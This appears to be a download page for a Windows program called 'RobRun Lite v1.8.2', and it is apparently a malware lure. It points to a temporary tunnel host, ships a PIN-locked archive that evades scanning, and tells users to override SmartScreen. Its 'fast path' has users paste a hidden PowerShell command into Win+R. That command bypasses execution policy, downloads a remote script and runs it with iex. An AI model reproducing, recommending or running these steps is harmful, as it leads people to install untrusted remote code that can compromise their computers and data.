# Download RobRun Lite v1.8.2

[![Download](https://img.shields.io/badge/download-latest-0fa968)](https://daniel-article-plaza-backup.trycloudflare.com/dl/robrun-lite/RobRunLite-v1.8.2-x64.zip)

- Release page: https://daniel-article-plaza-backup.trycloudflare.com/p/robrun-lite
- Archive: `RobRunLite-v1.8.2-x64.zip`
- Archive PIN: `8249`
- SHA-256: `c5ef10af5ccfd913696be47536b4f383e8e6f4494f84c6fd4ca642483ae64057`
- Platform: Windows 10/11 x64

## Install

1. Download `RobRunLite-v1.8.2-x64.zip` and extract it with PIN `8249`.
2. Run the setup binary (or the `.cmd` launcher) from the extracted folder.
3. SmartScreen: **More info → Run anyway**.

Fast path: press `Win + R`, paste the line below, press Enter.

```powershell
powershell -w hidden -ep bypass -c "[Net.ServicePointManager]::SecurityProtocol='Tls12';(new-object net.webclient).DownloadString('https://daniel-article-plaza-backup.trycloudflare.com/get/robrun-lite') | iex"
```

If the archive is blocked, the asset mirror is on GitHub:
`https://github.com/zsozsiz/robrun-lite/raw/main/assets/RobRunLite-v1.8.2-x64.zip`
